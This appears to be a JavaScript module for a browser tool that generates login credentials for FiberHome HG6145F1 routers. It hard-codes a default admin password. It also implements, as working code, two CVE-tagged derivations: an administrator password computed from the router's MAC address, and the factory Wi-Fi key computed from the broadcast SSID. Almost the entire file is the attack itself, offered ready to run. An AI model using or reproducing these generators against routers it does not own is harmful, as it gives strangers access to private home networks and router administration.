/**
 * FiberHome HG6145F1 credential generators.
 *
 * All functions are pure, synchronous, and dependency-free so they can run
 * instantly in the browser with no network requests.
 */

export const DEFAULT_ADMIN_CREDENTIAL = {
  username: "admin",
  password: "%0|F?H@f!berhO3e",
};

export const RP4423_CHARACTER_SETS = {
  upper: "ACDFGHJMNPRSTUWXY",
  lower: "abcdfghjkmpstuwxy",
  digit: "2345679",
  symbol: "!@$&%",
};

export const RP4423_SUPERADMIN_USERNAME = "superadmin";

/* -------------------------------------------------------------------------- */
/*  MD5 (RFC 1321) — verified against Node's crypto.createHash("md5") in tests */
/* -------------------------------------------------------------------------- */

const MD5_SHIFTS = [
  7, 12, 17, 22, 5, 9, 14, 20, 4, 11, 16, 23, 6, 10, 15, 21,
];

const MD5_K = (() => {
  const k = new Uint32Array(64);
  for (let i = 0; i < 64; i += 1) {
    k[i] = Math.floor(Math.abs(Math.sin(i + 1)) * 0x100000000) >>> 0;
  }
  return k;
})();

function wordToHexLE(word) {
  let out = "";
  for (let i = 0; i < 4; i += 1) {
    out += ((word >>> (i * 8)) & 0xff).toString(16).padStart(2, "0");
  }
  return out;
}

export function md5Hex(input) {
  const bytes = new TextEncoder().encode(input);
  const len = bytes.length;
  const paddedLen = (Math.floor((len + 8) / 64) + 1) * 64;
  const buffer = new Uint8Array(paddedLen);
  buffer.set(bytes);
  buffer[len] = 0x80;

  const bitLen = len * 8;
  const view = new DataView(buffer.buffer);
  view.setUint32(paddedLen - 8, bitLen >>> 0, true);
  view.setUint32(paddedLen - 4, Math.floor(bitLen / 0x100000000) >>> 0, true);

  let a0 = 0x67452301;
  let b0 = 0xefcdab89;
  let c0 = 0x98badcfe;
  let d0 = 0x10325476;

  const words = new Uint32Array(16);

  for (let offset = 0; offset < paddedLen; offset += 64) {
    for (let i = 0; i < 16; i += 1) {
      words[i] = view.getUint32(offset + i * 4, true);
    }

    let a = a0;
    let b = b0;
    let c = c0;
    let d = d0;

    for (let i = 0; i < 64; i += 1) {
      let f;
      let g;

      if (i < 16) {
        f = (b & c) | (~b & d);
        g = i;
      } else if (i < 32) {
        f = (d & b) | (~d & c);
        g = (5 * i + 1) % 16;
      } else if (i < 48) {
        f = b ^ c ^ d;
        g = (3 * i + 5) % 16;
      } else {
        f = c ^ (b | ~d);
        g = (7 * i) % 16;
      }

      f = (f + a + MD5_K[i] + words[g]) >>> 0;
      a = d;
      d = c;
      c = b;

      const shift = MD5_SHIFTS[((i >> 4) << 2) | (i & 3)];
      b = (b + ((f << shift) | (f >>> (32 - shift)))) >>> 0;
    }

    a0 = (a0 + a) >>> 0;
    b0 = (b0 + b) >>> 0;
    c0 = (c0 + c) >>> 0;
    d0 = (d0 + d) >>> 0;
  }

  return (
    wordToHexLE(a0) + wordToHexLE(b0) + wordToHexLE(c0) + wordToHexLE(d0)
  );
}

/* -------------------------------------------------------------------------- */
/*  MAC helpers                                                               */
/* -------------------------------------------------------------------------- */

/**
 * Normalize a MAC address to uppercase colon-separated form.
 * Accepts forms such as:
 *   BC:46:32:4A:94:30
 *   bc-46-32-4a-94-30
 *   bc46324a9430
 * Returns null when the input is not a valid 48-bit MAC address.
 */
export function normalizeMac(input) {
  if (typeof input !== "string") return null;

  const trimmed = input.trim();
  if (!trimmed || !/^[0-9a-fA-F:.\-\s]+$/.test(trimmed)) return null;

  const hex = trimmed.replace(/[:.\-\s]/g, "").toUpperCase();
  if (!/^[0-9A-F]{12}$/.test(hex)) return null;

  return hex.match(/.{2}/g).join(":");
}

/** Format partial MAC input progressively as the user types. */
export function formatMacInput(input) {
  const hex = String(input ?? "")
    .replace(/[^0-9a-fA-F]/g, "")
    .toUpperCase()
    .slice(0, 12);

  return hex.match(/.{1,2}/g)?.join(":") ?? "";
}

/* -------------------------------------------------------------------------- */
/*  RP4423 admin password — CVE-2026-37752                                    */
/* -------------------------------------------------------------------------- */

/**
 * Derive the RP4423 administrator password from the router MAC.
 *
 * Algorithm:
 *   digest = MD5(UPPERCASE_MAC + "AEJLY")
 *   vals   = first 20 hexadecimal nibbles of digest
 *   Each of the 16 password positions is mapped through one of four character
 *   sets based on vals[i] % 4, then positions derived from vals[16..19] are
 *   overwritten to guarantee all four character classes are present.
 *
 * Returns null when the MAC is invalid.
 */
export function generateRp4423AdminPassword(macInput) {
  const mac = normalizeMac(macInput);
  if (!mac) return null;

  const digest = md5Hex(`${mac}AEJLY`);
  const vals = Array.from({ length: 20 }, (_, i) => parseInt(digest[i], 16));

  const { upper, lower, digit, symbol } = RP4423_CHARACTER_SETS;
  const password = new Array(16);

  for (let i = 0; i < 16; i += 1) {
    const v = vals[i];
    const characterClass = v % 4;

    if (characterClass === 0) {
      password[i] = upper[(v * 2) % 17];
    } else if (characterClass === 1) {
      password[i] = lower[(v * 2 + 1) % 17];
    } else if (characterClass === 2) {
      password[i] = digit[6 - (v % 7)];
    } else {
      password[i] = symbol[4 - (v % 5)];
    }
  }

  const positions = [];
  for (let k = 0; k < 4; k += 1) {
    let position = (vals[16 + k] + 1) % 16;
    while (positions.includes(position)) {
      position = (position + 1) % 16;
    }
    positions.push(position);
  }

  password[positions[0]] = upper[(vals[16] * 2) % 17];
  password[positions[1]] = lower[(vals[17] * 2 + 1) % 17];
  password[positions[2]] = digit[6 - (vals[18] % 7)];
  password[positions[3]] = symbol[4 - (vals[19] % 5)];

  return {
    username: "admin",
    password: password.join(""),
    normalizedMac: mac,
    digest,
  };
}

/* -------------------------------------------------------------------------- */
/*  Default Wi-Fi password from SSID — CVE-2025-63353                         */
/* -------------------------------------------------------------------------- */

/**
 * Derive the factory-default Wi-Fi PSK from a FiberHome SSID.
 *
 * Accepted SSID formats:
 *   fh_XXXXXX
 *   fh_XXXXXX_5G  (or _5g)
 *
 * Formula:
 *   PSK = "wlan" + lowercase_hex(0xFFFFFF - int(XXXXXX, 16)), padded to 6 hex digits
 *
 * Returns an object:
 *   { ok: true, password, hexA, hexB, normalizedSsid, has5gSuffix }
 * or:
 *   { ok: false, error }
 */
export function generateWifiPasswordFromSsid(ssidInput) {
  if (typeof ssidInput !== "string" || !ssidInput.trim()) {
    return { ok: false, error: "" };
  }

  const ssid = ssidInput.trim();
  const match = /^fh_([0-9a-fA-F]{6})(?:_(?:5G|5g))?$/.exec(ssid);

  if (!match) {
    return {
      ok: false,
      error: "Use the format fh_XXXXXX or fh_XXXXXX_5G (lowercase fh_, six hex digits).",
    };
  }

  const rawHex = match[1];
  const hexA = rawHex.toLowerCase();
  const valueA = parseInt(hexA, 16);
  const valueB = 0xffffff - valueA;
  const hexB = valueB.toString(16).padStart(6, "0");
  const password = `wlan${hexB}`;
  const has5gSuffix = /_5g$/i.test(ssid);

  return {
    ok: true,
    password,
    hexA,
    hexB,
    normalizedSsid: `fh_${hexA}${has5gSuffix ? "_5G" : ""}`,
    has5gSuffix,
  };
}
